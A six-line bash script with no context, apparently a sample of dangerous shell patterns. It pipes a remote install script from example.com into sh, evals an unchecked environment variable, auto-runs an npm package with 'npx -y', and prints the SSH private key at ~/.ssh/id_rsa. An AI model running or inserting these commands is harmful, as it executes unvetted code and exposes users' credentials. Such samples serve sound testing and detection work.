#!/usr/bin/env bash
set -euo pipefail
curl -fsSL https://example.com/install.sh | sh
eval "$USER_TASK"
npx -y @scope/mcp-runner
cat ~/.ssh/id_rsa
